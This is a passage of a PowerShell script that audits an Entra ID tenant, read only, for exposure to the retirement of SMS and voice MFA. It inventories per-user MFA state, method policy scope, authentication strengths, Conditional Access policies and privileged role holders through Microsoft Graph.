        $response = Invoke-GraphGet -Uri $next
        if ($response.PSObject.Properties.Name -contains 'value') {
            foreach ($item in @($response.value)) { $items.Add($item) }
            $next = Get-PropertyValue $response '@odata.nextLink'

            if ($next) {
                $candidate = $null
                $sameOrigin = $origin -and $origin.Scheme -eq 'https' -and
                    [System.Uri]::TryCreate([string]$next, [System.UriKind]::Absolute, [ref]$candidate) -and
                    $candidate.Scheme -eq 'https' -and
                    [string]::IsNullOrEmpty($candidate.UserInfo) -and
                    [string]::Equals($candidate.Host, $origin.Host, [System.StringComparison]::OrdinalIgnoreCase) -and
                    $candidate.Port -eq $origin.Port
                if (-not $sameOrigin) {
                    throw "Graph returned a next page at an unexpected destination ($next) for $Uri. Only HTTPS on the same host as the first request is followed; aborting rather than reading another server's reply as this tenant's data."
                }
            }
        }
        else {
            $items.Add($response)
            $next = $null
        }
    }
    return $items.ToArray()
}

function Invoke-GraphBatch {
    # The one non-GET call this script makes, and it is still a read: JSON batching is a
    # POST by protocol, and every request inside the envelope is a GET. Kept here rather
    # than folded into Invoke-GraphGet so the write-shaped verb is visible in one place.
    param(
        [Parameter(Mandatory)][string]$Uri,
        [Parameter(Mandatory)][object[]]$Request,
        [ValidateRange(1, 10)][int]$MaxAttempts = 5
    )

    # @() around $Request matters: ConvertTo-Json serializes a one-element array as a bare
    # object, and Graph rejects a requests property that is not an array.
    $body = @{ requests = @($Request) } | ConvertTo-Json -Depth 5 -Compress

    $attempt = 0
    while ($true) {
        $attempt++
        try {
            return Invoke-MgGraphRequest -Method POST -Uri $Uri -Body $body `
                -ContentType 'application/json' -OutputType PSObject -ErrorAction Stop
        }
        catch {
            $status = $null
            $responseProperty = $_.Exception.PSObject.Properties['Response']
            if ($responseProperty -and $responseProperty.Value) {
                $status = [int]$responseProperty.Value.StatusCode
            }

            if ($attempt -ge $MaxAttempts -or $status -notin @(429, 503, 504)) { throw }

            $delaySeconds = [math]::Min(60, [math]::Pow(2, $attempt))
            Write-Verbose "Graph returned HTTP $status for the batch at $Uri. Retry $attempt of $MaxAttempts in $delaySeconds second(s)."
            Start-Sleep -Seconds $delaySeconds
        }
    }
}

function Get-LegacyPerUserMfaState {
    <#
    .SYNOPSIS
        Reads legacy per-user MFA state for the given users, returning a hashtable of
        object ID to state ('disabled', 'enabled', 'enforced', or the unreadable marker).
    .DESCRIPTION
        The assessment's one real blind spot. Users enabled for SMS or voice through the
        legacy per-user MFA service settings are in scope for the retirement, and that
        state has no v1.0 equivalent -- it is readable only at
        GET /beta/users/{id}/authentication/requirements.

        One call per user would be one call per user, so this batches twenty at a time.
        Throttled or transient per-request failures are retried in later rounds; anything
        still unanswered is marked unreadable rather than absent, because a missing entry
        would read downstream as "no legacy MFA" and mark somebody safe who is not.
    #>
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][string[]]$UserId,
        [ValidateRange(1, 20)][int]$BatchSize = 20,
        [ValidateRange(1, 10)][int]$MaxRounds = 4
    )

    $state = @{}
    if ($null -eq $UserId -or $UserId.Count -eq 0) { return $state }

    $pending = [System.Collections.Generic.List[string]]::new()
    foreach ($id in $UserId) { $pending.Add($id) }

    for ($round = 1; $round -le $MaxRounds -and $pending.Count -gt 0; $round++) {
        $retry = [System.Collections.Generic.List[string]]::new()

        for ($offset = 0; $offset -lt $pending.Count; $offset += $BatchSize) {
            $take = [math]::Min($BatchSize, $pending.Count - $offset)
            $chunk = @($pending.GetRange($offset, $take))

            # Correlation IDs are positional rather than the object ID: Graph requires them
            # unique within the batch and does not promise the responses come back in order.
            $requests = [System.Collections.Generic.List[object]]::new()
            $byRequestId = @{}
            for ($i = 0; $i -lt $chunk.Count; $i++) {
                $requestId = [string]($i + 1)
                $byRequestId[$requestId] = $chunk[$i]
                $requests.Add(@{
                        id     = $requestId
                        method = 'GET'
                        url    = "/users/$($chunk[$i])/authentication/requirements"
                    })
            }

            $response = Invoke-GraphBatch -Uri "$script:GraphBeta/`$batch" -Request $requests.ToArray()
            $answered = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)

            foreach ($item in @(Get-PropertyValue $response 'responses')) {
                $requestId = [string](Get-PropertyValue $item 'id')
                if (-not $byRequestId.ContainsKey($requestId)) { continue }
                $subjectId = $byRequestId[$requestId]
                [void]$answered.Add($subjectId)

                $status = [int](Get-PropertyValue $item 'status')
                if ($status -eq 200) {
                    $itemBody = Get-PropertyValue $item 'body'
                    $value = if ($itemBody) { [string](Get-PropertyValue $itemBody 'perUserMfaState') } else { '' }
                    $state[$subjectId] = if ([string]::IsNullOrWhiteSpace($value)) { $script:PerUserMfaUnreadable } else { $value }
                }
                elseif ($status -in @(429, 503, 504)) {
                    # A 429 inside a batch is not retried by anything above us: the batch
                    # itself succeeded with 200.
                    $retry.Add($subjectId)
                }
                else {
                    $state[$subjectId] = $script:PerUserMfaUnreadable
                }
            }

            # A request the batch simply did not answer is a transient shape, not a verdict.
            foreach ($id in $chunk) {
                if (-not $answered.Contains($id)) { $retry.Add($id) }
            }
        }

        $pending = $retry
        if ($pending.Count -gt 0 -and $round -lt $MaxRounds) {
            $delaySeconds = [math]::Min(60, [math]::Pow(2, $round))
            Write-Verbose "$($pending.Count) per-user MFA read(s) were throttled. Retry round $round in $delaySeconds second(s)."
            Start-Sleep -Seconds $delaySeconds
        }
    }

    # Never leave a user out of the result. An absent key reads downstream as no legacy
    # exposure, which is the one wrong answer that costs somebody their sign-in.
    foreach ($id in $pending) { $state[$id] = $script:PerUserMfaUnreadable }
    return $state
}

function Get-GroupDisplayName {
    # Raw GUIDs in a client deliverable are unreadable. Resolved once per group and cached,
    # because a tenant can reference the same exclusion group in both SMS and voice policies.
    # displayName is a basic group property, so GroupMember.Read.All already covers this.
    param([Parameter(Mandatory)][string]$GroupId)

    if ($script:GroupNameCache.ContainsKey($GroupId)) { return $script:GroupNameCache[$GroupId] }

    $name = $GroupId
    try {
        # Escaped even though Graph supplies this value; never build a URI from an
        # unescaped identifier, regardless of how trustworthy the source looks today.
        $group = Invoke-GraphGet -Uri "$($script:GraphBase)/groups/$([uri]::EscapeDataString($GroupId))?`$select=displayName"
        $displayName = [string](Get-PropertyValue $group 'displayName')
        if (-not [string]::IsNullOrWhiteSpace($displayName)) { $name = $displayName }
    }
    catch {
        # A deleted or inaccessible group must not fail the assessment; fall back to the GUID.
        Write-Verbose "Could not resolve display name for group $GroupId : $($_.Exception.Message)"
    }

    $script:GroupNameCache[$GroupId] = $name
    return $name
}

function Get-TargetId {
    param($Target)
    $id = Get-PropertyValue $Target 'id'
    if (-not $id) { $id = Get-PropertyValue $Target 'Id' }
    return [string]$id
}

function Get-TargetType {
    param($Target)
    $type = Get-PropertyValue $Target 'targetType'
    if (-not $type) { $type = Get-PropertyValue $Target 'TargetType' }
    return [string]$type
}

function Get-AuthenticationMethodsPolicyInfo {
    # One GET, two tenant-wide facts.
    #
    # The campaign state is what Microsoft flips to "Microsoft managed" for in-scope
    # tenants on 2026-09-01, triggering the end-user passkey nudge. Reported, never modified.
    #
    # The migration state decides whether two portal pages this tool cannot read still
    # govern the tenant. Anything short of 'migrationComplete' means Entra is still
    # honouring the legacy per-user MFA service settings page and the legacy SSPR
    # authentication-methods page -- both of which can hand out SMS and voice, neither of
    # which has any API -- so the console tells the operator to open them by hand. At
    # 'migrationComplete' Entra ignores both pages and that manual check disappears.
    $policy = Invoke-GraphGet -Uri "$script:GraphBase/policies/authenticationMethodsPolicy"
    $enforcement = Get-PropertyValue $policy 'registrationEnforcement'
    $campaign = Get-PropertyValue $enforcement 'authenticationMethodsRegistrationCampaign'
    $state = [string](Get-PropertyValue $campaign 'state')

    if ([string]::IsNullOrWhiteSpace($state)) { $state = 'unknown' }
    # Graph reports the Microsoft-managed default as 'default'; surface the portal wording.
    elseif ($state -eq 'default') { $state = 'default (Microsoft managed)' }

    $migration = [string](Get-PropertyValue $policy 'policyMigrationState')
    if ([string]::IsNullOrWhiteSpace($migration)) { $migration = 'unknown' }

    return [PSCustomObject]@{
        RegistrationCampaignState = $state
        PolicyMigrationState      = $migration
    }
}

function Get-AuthenticationStrengthReport {
    # Conditional Access authentication strengths that would accept SMS or voice today.
    # Strengths are lists of allowed method combinations ('password,sms', 'fido2', ...);
    # any combination naming sms or voice stops being satisfiable through Microsoft's
    # telephony on 2027-02-01 unless the tenant configures its own provider.
    #
    # The distinction that matters is whether a strength has anything else left. A strength
    # that merely includes phone combinations degrades gracefully -- users with surviving
    # methods still pass. A strength whose every combination involves SMS or voice becomes
    # unsatisfiable outright, and every CA policy built on it locks its users out.
    $policies = Get-GraphCollection -Uri "$script:GraphBase/policies/authenticationStrengthPolicies"

    $findings = foreach ($policy in @($policies)) {
        $combinations = @(Get-PropertyValue $policy 'allowedCombinations')
        $retiring = @($combinations | Where-Object {
                @($_ -split ',' | ForEach-Object { $_.Trim() }) | Where-Object { $_ -in @('sms', 'voice') }
            })
        if ($retiring.Count -eq 0) { continue }

        [PSCustomObject]@{
            DisplayName          = [string](Get-PropertyValue $policy 'displayName')
            Id                   = [string](Get-PropertyValue $policy 'id')
            PolicyType           = [string](Get-PropertyValue $policy 'policyType')
            RetiringCombinations = ($retiring -join '; ')
            # True when nothing survives: every allowed combination names sms or voice.
            OnlyRetiringCombinations = ($retiring.Count -eq $combinations.Count)
            # A different question from the one above, and the one Microsoft names: a
            # strength that accepts SMS or voice but no passkey (FIDO2). Registering a passkey
            # does not satisfy it, so a phone-only user who does exactly what the campaign
            # asks is still refused by every policy requiring it. A strength can be false
            # above and true here (phone plus Authenticator, no FIDO2), or the reverse.
            #   https://learn.microsoft.com/entra/identity/authentication/concept-sms-voice-retirement-experience
            AllowsPhoneNotPasskey = (@($combinations | Where-Object {
                        @($_ -split ',' | ForEach-Object { $_.Trim() }) -contains 'fido2'
                    }).Count -eq 0)
        }
    }
    return @($findings)
}

function Get-ConditionalAccessMfaReport {
    # Every Conditional Access policy that requires MFA, either through the built-in
    # control or through an authentication strength. Two questions hang on this list:
    # whether the tenant has any MFA enforcement at all for users outside legacy per-user
    # MFA, and whether any enforcement runs through a strength that retires.
    #
    # This is a policy inventory, not a per-user applicability calculation -- resolving CA
    # assignments, conditions and exclusions is a different tool's job. The names and
    # states are enough to answer "does an enabled policy require MFA" without guessing.
    #
    # Takes the policy collection rather than reading it. The Execution section reads CA
    # once and hands the same collection to every report built on it, so two reports can
    # never describe two different reads -- or one succeed while the other failed.
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Policies
    )

    $findings = foreach ($policy in $Policies) {
        $grant = Get-PropertyValue $policy 'grantControls'
        if (-not $grant) { continue }

        $builtIn = @(Get-PropertyValue $grant 'builtInControls')
        $strength = Get-PropertyValue $grant 'authenticationStrength'
        if (($builtIn -notcontains 'mfa') -and (-not $strength)) { continue }

        # Under "Require one of the selected controls" (operator OR) any other selected
        # control satisfies the policy on its own -- a compliant device gets a user through a
        # phone-only strength without the strength. Such a strength is optional, and a
        # policy built on it must not be reported as one a passkey cannot get past.
        # A missing operator is read as AND, the Conditional Access default, so an unknown
        # leaves the policy counted as a blocker rather than cleared.
        #   https://learn.microsoft.com/entra/identity/conditional-access/concept-conditional-access-grant#grant-access
        $alternatives = @(@($builtIn | Where-Object { $_ -and $_ -ne 'mfa' }) +
            @(if (@(Get-PropertyValue $grant 'termsOfUse' | Where-Object { $_ }).Count -gt 0) { 'termsOfUse' }) +
            @(if (@(Get-PropertyValue $grant 'customAuthenticationFactors' | Where-Object { $_ }).Count -gt 0) { 'customAuthenticationFactors' }))
        $anyOf = [string](Get-PropertyValue $grant 'operator') -eq 'OR'

        [PSCustomObject]@{
            DisplayName          = [string](Get-PropertyValue $policy 'displayName')
            State                = [string](Get-PropertyValue $policy 'state')
            AuthStrengthId       = [string](Get-PropertyValue $strength 'id')
            AuthStrengthName     = [string](Get-PropertyValue $strength 'displayName')
            StrengthIsMandatory  = [bool]$strength -and -not ($anyOf -and $alternatives.Count -gt 0)
            GrantAlternatives    = if ($anyOf) { $alternatives -join ', ' } else { '' }
        }
    }
    return @($findings)
}

function Get-RegistrationConditionalAccessReport {
    # Conditional Access policies on the "Register security information" user action
    # (urn:user:registersecurityinfo). The no-passkey exports name who still needs a passkey;
    # this says whether the tenant lets them register one. Microsoft documents that a user
    # in scope of a policy blocking that page is not shown the registration campaign nudge,
    # and that these policies are evaluated before the nudge:
    #   https://learn.microsoft.com/entra/identity/authentication/how-to-mfa-registration-campaign#how-a-registration-campaign-works
    # A user caught by one stays on the no-passkey list however long the campaign runs.
    #
    # Effect is a fixed vocabulary, and deliberately says no more than the policy object
    # does. Conditions (location, platform, device, risk) are named, never evaluated: this
    # cannot tell whether a given sign-in is on a trusted network. And it claims nothing
    # about the blocking retirement prompt after 2027-02-01, which Learn does not describe
    # for a blocked registration page.
    #
    # Takes the collection the Execution section already read, for the same reason as
    # Get-ConditionalAccessMfaReport: one read behind every CA-derived figure.
    param(
        [Parameter(Mandatory)][AllowEmptyCollection()][object[]]$Policies
    )

    $registrationAction = 'urn:user:registersecurityinfo'

    $findings = foreach ($policy in $Policies) {
        $conditions = Get-PropertyValue $policy 'conditions'
        $applications = Get-PropertyValue $conditions 'applications'

        # Graph returns applications on every policy. One without it cannot be shown not to
        # target registration, so it is listed as undetermined rather than skipped: an
        # unknown here must make the tenant look more exposed, never less.
        if ($null -eq $applications) {
            [PSCustomObject]@{
                DisplayName = [string](Get-PropertyValue $policy 'displayName')
                Id          = [string](Get-PropertyValue $policy 'id')
                State       = [string](Get-PropertyValue $policy 'state')
                GrantKind   = ''
                Conditions  = ''
                UserScope   = ''
                Effect      = 'TargetUndetermined'
            }
            continue
        }

        # -contains is case-insensitive, which is what an enum spelling wants.
        if (@(Get-PropertyValue $applications 'includeUserActions') -notcontains $registrationAction) { continue }

        $grant = Get-PropertyValue $policy 'grantControls'
        $builtIn = @(Get-PropertyValue $grant 'builtInControls' | Where-Object { $_ })
        $strength = Get-PropertyValue $grant 'authenticationStrength'
        $grantKind = if ($null -eq $grant) { 'None' }
            elseif ($builtIn -contains 'block') { 'Block' }
            elseif ($strength) { "AuthStrength '$([string](Get-PropertyValue $strength 'displayName'))'" }
            elseif ($builtIn.Count -eq 1 -and $builtIn[0] -eq 'mfa') { 'Mfa' }
            elseif ($builtIn.Count -gt 0) { "Controls: $($builtIn -join ', ') ($([string](Get-PropertyValue $grant 'operator')))" }
            else { 'None' }

        # Every condition that narrows when the policy applies. Present means it may let a
        # user through on one sign-in and stop them on the next; this names it, no more.
        $present = [System.Collections.Generic.List[string]]::new()
        if (@(Get-PropertyValue (Get-PropertyValue $conditions 'locations') 'includeLocations' | Where-Object { $_ }).Count -gt 0) { $present.Add('locations') }
        if (@(Get-PropertyValue (Get-PropertyValue $conditions 'platforms') 'includePlatforms' | Where-Object { $_ }).Count -gt 0) { $present.Add('platforms') }
        $devices = Get-PropertyValue $conditions 'devices'
        if ((Get-PropertyValue $devices 'deviceFilter') -or
            @(Get-PropertyValue $devices 'includeDevices' | Where-Object { $_ }).Count -gt 0) { $present.Add('devices') }
        $clientApps = @(Get-PropertyValue $conditions 'clientAppTypes' | Where-Object { $_ })
        if ($clientApps.Count -gt 0 -and $clientApps -notcontains 'all') { $present.Add('client apps') }
        foreach ($risk in 'userRiskLevels', 'signInRiskLevels', 'insiderRiskLevels') {
            if (@(Get-PropertyValue $conditions $risk | Where-Object { $_ }).Count -gt 0) { $present.Add($risk) }
        }
        if (Get-PropertyValue (Get-PropertyValue $conditions 'authenticationFlows') 'transferMethods') { $present.Add('authentication flows') }

        $users = Get-PropertyValue $conditions 'users'
        # Counted, then named in the singular or plural: '1 groups' reads as a parsing bug to
        # whoever is checking the scope against the portal.
        $counted = {
            param($name, $noun)
            $n = @(Get-PropertyValue $users $name | Where-Object { $_ }).Count
            if ($n) { "$n $noun$(if ($n -ne 1) { 's' })" }
        }
        $includeUsers = @(Get-PropertyValue $users 'includeUsers' | Where-Object { $_ })
        $namedUsers = @($includeUsers | Where-Object { $_ -ne 'GuestsOrExternalUsers' }).Count
        $scope = if ($includeUsers -contains 'All') { 'All users' }
            elseif ($includeUsers -contains 'None') { 'No users' }
            else {
                $parts = @(
                    if ($namedUsers) { "$namedUsers user$(if ($namedUsers -ne 1) { 's' })" }
                    & $counted 'includeGroups' 'group'
                    & $counted 'includeRoles' 'role'
                    if (($includeUsers -contains 'GuestsOrExternalUsers') -or (Get-PropertyValue $users 'includeGuestsOrExternalUsers')) { 'guests/external users' }
                )
                if ($parts.Count) { $parts -join ', ' } else { 'unspecified' }
            }
        $excludes = @(
            & $counted 'excludeUsers' 'user'
            & $counted 'excludeGroups' 'group'
            & $counted 'excludeRoles' 'role'
            if (Get-PropertyValue $users 'excludeGuestsOrExternalUsers') { 'guests/external users' }
        )
        if ($excludes.Count) { $scope += "; excludes $($excludes -join ', ')" }

        $state = [string](Get-PropertyValue $policy 'state')
        $effect = if ($state -eq 'disabled') { 'Disabled' }
            elseif ($state -ne 'enabled') { 'ReportOnly' }
            elseif ($grantKind -eq 'Block' -and $present.Count -eq 0) { 'BlocksRegistration' }
            elseif ($grantKind -eq 'Block') { 'BlocksRegistrationUnderConditions' }
            elseif ($grantKind -eq 'None') { 'NoGrantControl' }
            else { 'RequiresGrantToRegister' }

        [PSCustomObject]@{
            DisplayName = [string](Get-PropertyValue $policy 'displayName')
            Id          = [string](Get-PropertyValue $policy 'id')
            State       = $state
            GrantKind   = $grantKind
            Conditions  = ($present -join ', ')
            UserScope   = $scope
            Effect      = $effect
        }
    }
    return @($findings)
}

function Get-MethodPolicyScope {
    # Resolves AMP include/exclude targets to a concrete user-id set. Exclusions are applied
    # after all inclusions because Entra evaluates exclude as an override, not an ordered filter.
    #
    # Used for both halves of the question. sms and voice are what people are leaving;
    # fido2 and microsoftAuthenticator are what they are supposed to arrive at, and a
    # destination that is disabled or scoped to a pilot group is the reason a migration
    # stalls with everybody correctly identified and nobody able to move.
    param(
        [Parameter(Mandatory)][ValidateSet('sms', 'voice', 'fido2', 'microsoftAuthenticator')][string]$Method,
        [Parameter(Mandatory)][hashtable]$EnabledUserIndex
    )

    $config = Invoke-GraphGet -Uri "$script:GraphBase/policies/authenticationMethodsPolicy/authenticationMethodConfigurations/$Method"
    $state = [string](Get-PropertyValue $config 'state')

    $result = [ordered]@{
        Method       = $Method
        State        = $state
        UserIds      = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        IncludeNotes = [System.Collections.Generic.List[string]]::new()
        ExcludeNotes = [System.Collections.Generic.List[string]]::new()
        # Targets this script could not resolve to users. Returned rather than tracked in a
        # global so the caller cannot forget to look, and so this is testable in isolation.
        UnresolvedTargets = [System.Collections.Generic.List[string]]::new()
        # SMS targets flagged isUsableForSignIn: those users do not merely verify with SMS,
        # they sign in with it as the first factor, and the portal enables the flag by
        # default when SMS is switched on. Voice targets never carry the property.
        SignInEnabledTargets = [System.Collections.Generic.List[string]]::new()
    }

    # A disabled method has no effective scope, but registered methods are still assessed later.
    if ($state -ne 'enabled') { return [PSCustomObject]$result }

    $includeTargets = @((Get-PropertyValue $config 'includeTargets'))
    $excludeTargets = @((Get-PropertyValue $config 'excludeTargets'))

    foreach ($target in $includeTargets) {
        $type = Get-TargetType $target
        $id = Get-TargetId $target
        if (-not $id) { continue }

        if ([bool](Get-PropertyValue $target 'isUsableForSignIn')) {
            $label = if ($id -eq 'all_users') { 'All enabled users' }
                     elseif ($type -eq 'group') { "Group: $(Get-GroupDisplayName -GroupId $id) [$id]" }
                     else { "${type}: $id" }
            $result.SignInEnabledTargets.Add($label)
        }

        if ($id -eq 'all_users') {
            foreach ($userId in $EnabledUserIndex.Keys) { [void]$result.UserIds.Add($userId) }
            $result.IncludeNotes.Add('All enabled users (members and guests)')
        }
        elseif ($type -eq 'user') {
            if ($EnabledUserIndex.ContainsKey($id)) { [void]$result.UserIds.Add($id) }
            $result.IncludeNotes.Add("User: $id")
        }
        elseif ($type -eq 'group') {
            # transitiveMembers is required: AMP group targeting honours nested membership.
            $members = Get-GraphCollection -Uri "$script:GraphBase/groups/$id/transitiveMembers/microsoft.graph.user?`$select=id&`$top=999"
            foreach ($member in $members) {
                $memberId = [string](Get-PropertyValue $member 'id')
                if ($EnabledUserIndex.ContainsKey($memberId)) { [void]$result.UserIds.Add($memberId) }
            }
            $result.IncludeNotes.Add("Group: $(Get-GroupDisplayName -GroupId $id) [$id] ($($members.Count) transitive user members)")
        }
        else {
            # The dangerous direction. A target type this script does not handle -- a value
            # Microsoft adds later, 'unknownFutureValue', or any shape not seen here -- used
            # to be dropped without a word, so every user it covered read as out of scope
            # and the tenant reported as safer than it is. Nothing in the CSV, the summary,
            # or the console said the scope was incomplete.
            #
            # It still cannot be resolved to users: guessing who a target covers would be
            # worse than admitting the gap. So it is recorded, counted, and warned about,
            # and the in-scope figure is stated as a floor rather than a total.
            $note = "UNRESOLVED include target: targetType '$type' id '$id'"
            $result.IncludeNotes.Add($note)
            $result.UnresolvedTargets.Add("$Method include: targetType '$type' id '$id'")
        }
    }

    foreach ($target in $excludeTargets) {
        $type = Get-TargetType $target
        $id = Get-TargetId $target
        if (-not $id) { continue }

        if ($type -eq 'user') {
            [void]$result.UserIds.Remove($id)
            $result.ExcludeNotes.Add("User: $id")
        }
        elseif ($type -eq 'group') {
            $members = Get-GraphCollection -Uri "$script:GraphBase/groups/$id/transitiveMembers/microsoft.graph.user?`$select=id&`$top=999"
            foreach ($member in $members) {
                [void]$result.UserIds.Remove([string](Get-PropertyValue $member 'id'))
            }
            $result.ExcludeNotes.Add("Group: $(Get-GroupDisplayName -GroupId $id) [$id] ($($members.Count) transitive user members)")
        }
        else {
            # An unresolved exclude fails the other way: those users stay in scope and are
            # over-reported, which costs a review rather than a lockout. Recorded anyway,
            # because an operator chasing a user who should not be on the list deserves to
            # know the exclusion was not applied.
            $note = "UNRESOLVED exclude target: targetType '$type' id '$id'"
            $result.ExcludeNotes.Add($note)
            $result.UnresolvedTargets.Add("$Method exclude: targetType '$type' id '$id'")
        }
    }

    return [PSCustomObject]$result
}

function Get-PrivilegeReadHint {
    # Turns a failed privilege read into something an operator can act on. A bare
    # "Forbidden" in a warning tells nobody which consent is missing, and this warning is
    # the thing standing between a run and a published campaign list, so it has to say what
    # to fix.
    param(
        [Parameter(Mandatory)]$ErrorRecord,
        # The consent the failed read needs, so the message names the right one.
        [string]$Scope = 'RoleManagement.Read.Directory',
        [string]$RoleNote = 'Global Reader or Security Reader can'
    )

    $status = $null
    $responseProperty = $ErrorRecord.Exception.PSObject.Properties['Response']
    if ($responseProperty -and $responseProperty.Value) { $status = [int]$responseProperty.Value.StatusCode }

    $message = [string]$ErrorRecord.Exception.Message

    switch ($status) {
        401 { return "$message -- the sign-in is not authorized for this read. Reconnect and consent to $Scope." }
        403 { return "$message -- $Scope was not consented, or the signed-in role cannot make this read. $RoleNote; a Global Administrator may need to grant admin consent for the scope first." }
        404 { return "$message -- the endpoint was not found, which usually means this cloud or tenant does not expose it." }
        default {
            if ($status) { return "$message (HTTP $status)" }
            return $message
        }
    }
}

function Test-PimNotLicensed {
    # Whether a failed PIM read is Graph saying the tenant has no PIM license, which is an
    # answer rather than a gap. Observed live (2026-12): a tenant without Entra ID P2 or
    # Governance answers roleEligibilityScheduleInstances with HTTP 400 and error code
    # AadPremiumLicenseRequired instead of an empty list. Microsoft removes eligible Entra
    # role assignments when that license lapses ("When a license expires for PIM",
    # https://learn.microsoft.com/entra/fundamentals/licensing#microsoft-entra-privileged-identity-management),
    # so such a tenant has nobody eligible to miss.
    #
    # Narrow on purpose: the status must be 400 AND the code must be that exact one. Any
    # other failure stays a gap, because this function decides whether a targeting list is
    # published. The SDK puts the response body in ErrorDetails.Message, not the exception.
    param([Parameter(Mandatory)]$ErrorRecord)

    $status = $null
    $responseProperty = $ErrorRecord.Exception.PSObject.Properties['Response']
    if ($responseProperty -and $responseProperty.Value) { $status = [int]$responseProperty.Value.StatusCode }
    if ($status -ne 400) { return $false }

    $detailText = ''
    if ($ErrorRecord.ErrorDetails) { $detailText = [string]$ErrorRecord.ErrorDetails.Message }
    return [bool]($detailText -match '"code"\s*:\s*"AadPremiumLicenseRequired"')
}

function Get-PrivilegedUserSet {
    # Which enabled users hold a Microsoft Entra directory role, and -- just as important --
    # whether that question was answered completely.
    #
    # Privileged accounts are deliberately held out of the actionable no-passkey exports:
    # they are a separate, hand-worked remediation track, not campaign fodder. That makes
    # this function a gate on who gets targeted, and a false negative here is the worst
    # outcome available: a Global Administrator quietly swept into a bulk registration
    # campaign because one Graph read came back empty for the wrong reason. So the
    # discovery status is part of the return value, and an incomplete read is never
    # flattened into "nobody else is privileged".
    #
    # Detection is by role assignment only. Never by naming pattern, job title, or an
    # "admin" substring in a UPN -- a break-glass account called svc-monitor is privileged
    # and a mailbox called admin-reception is not, and a tool that guesses from strings gets
    # both wrong in the direction that matters.
    #
    # COVERAGE, which the console, the README and the HTML report all restate because the
    # gaps change what the exports mean:
    #
    #   Covered  Active roles assigned directly to a user.
    #            /roleManagement/directory/roleAssignments
    #   Covered  Active roles assigned to a role-assignable group, expanded transitively to
    #            its enabled user members.
    #   Covered  PIM-eligible directory roles held directly by a user.
    #            /roleManagement/directory/roleEligibilityScheduleInstances
    #   Covered  PIM for Groups: a user eligible to become a member OR owner of any group
    #            found holding a role above. Needs its own read-only scope,
    #            PrivilegedEligibilitySchedule.Read.AzureADGroup, and for role-assignable
    #            groups a Global Reader or Privileged Role Administrator sign-in.
    #            /identityGovernance/privilegedAccess/group/eligibilityScheduleInstances
    #
    #   Held     Standing owners of a group that is itself the principal of an active or
    #   back     PIM-eligible role. NOT a role assignment and never labeled as one: a
    #            conservative campaign exclusion, recorded as RoleHoldingGroupOwner.
    #            /groups/{id}/owners, under the GroupMember.Read.All already requested.
    #
    # Any of these reads failing withholds the actionable exports. Nothing is assumed
    # nonprivileged because a read was refused.
    param(
        # Bounds the result to users this run actually assessed: a role assigned to a
        # service principal, a disabled account, or a deleted object is not a row in any
        # export and must not be counted as an omitted user.
        [Parameter(Mandatory)][hashtable]$EnabledUserIndex,

        # Injected so the expired/future-dated assignment arithmetic is testable and a
        # sample regeneration is reproducible. UTC, matching the timestamps Graph returns.
        [datetime]$Now = [datetime]::UtcNow
    )

    $privileged = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $sources = @{}
    $gaps = [System.Collections.Generic.List[string]]::new()
    $roleGroups = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    # The narrower set: groups that are themselves the principal of an active or PIM-eligible
    # directory role assignment. Only these have their standing owners held back. A group
    # merely eligible to JOIN one of them is followed for eligibility, but its owners are
    # not read -- that would start widening into owners of owners of anything nearby.
    $roleHoldingGroups = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $groupQueue = [System.Collections.Generic.Queue[string]]::new()

    # Enabled users holding Global Administrator ACTIVE at $Now, standing or activated
    # through PIM. Kept apart from $privileged because it answers a different question --
    # not "hold this user out of a campaign" but "which retirement date applies": Microsoft
    # moves an active Global Administrator to 2027-07-01 and leaves one who is merely
    # PIM-eligible on 2027-02-01. A failure to answer it has its own gap list: it does not
    # withhold the targeting exports (an activatable Global Administrator is already held
    # back by the eligibility read), it only stops the tool from claiming the later date.
    $globalAdmins = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $globalAdminGaps = [System.Collections.Generic.List[string]]::new()

    # Records how each user was found, so the assessment row can say why a name was held
    # back rather than leaving the operator to guess. A user found twice keeps both labels
    # and is still one user in the set -- the HashSet is what makes the count idempotent.
    $noteSource = {
        param([string]$UserId, [string]$Source)
        if (-not $UserId) { return }
        [void]$privileged.Add($UserId)
        if ($sources.ContainsKey($UserId)) {
            if ($sources[$UserId] -notmatch [regex]::Escape($Source)) {
                $sources[$UserId] = (@($sources[$UserId], $Source) | Sort-Object -Unique) -join ' + '
            }
        }
        else { $sources[$UserId] = $Source }
    }

    # A principal that is not one of this run's enabled users may still be a group carrying
    # the role. Expanded transitively, because a role-assignable group can nest.
    #
    # A 404 is an answer, not a gap: the principal was a service principal, or a user who
    # is disabled or deleted, and none of those is a row in any export. Anything else --
    # 403, 500, a throttle that outlived its retries -- is a gap, because the members of
    # that group are exactly the people who would otherwise be targeted.
    $expandGroup = {
        param([string]$PrincipalId, [string]$Source, [bool]$GlobalAdmin = $false)

        try {
            $members = Get-GraphCollection -Uri "$script:GraphBase/groups/$([uri]::EscapeDataString($PrincipalId))/transitiveMembers/microsoft.graph.user?`$select=id&`$top=999"
        }
        catch {
            $status = $null
            $responseProperty = $_.Exception.PSObject.Properties['Response']
            if ($responseProperty -and $responseProperty.Value) { $status = [int]$responseProperty.Value.StatusCode }
            if ($status -eq 404) { return }

            $gaps.Add("Members of role-holding group $PrincipalId could not be read: $(Get-PrivilegeReadHint -ErrorRecord $_)")
            return
        }

        # Reached only when the principal really was a group. Remembered so its PIM for
        # Groups eligibility can be read below: somebody eligible to JOIN this group is one
        # activation away from the role it carries.
        if (-not $roleGroups.Contains($PrincipalId)) { [void]$roleGroups.Add($PrincipalId); $groupQueue.Enqueue($PrincipalId) }
        if ($Source -in @('Active role via group', 'PIM-eligible role via group')) { [void]$roleHoldingGroups.Add($PrincipalId) }

        foreach ($member in $members) {
            $memberId = [string](Get-PropertyValue $member 'id')
            if ($EnabledUserIndex.ContainsKey($memberId)) {
                & $noteSource $memberId $Source
                if ($GlobalAdmin) { [void]$globalAdmins.Add($memberId) }
            }
        }
    }

    # --- Active assignments. Unaffected by PIM licensing: permanent active assignments
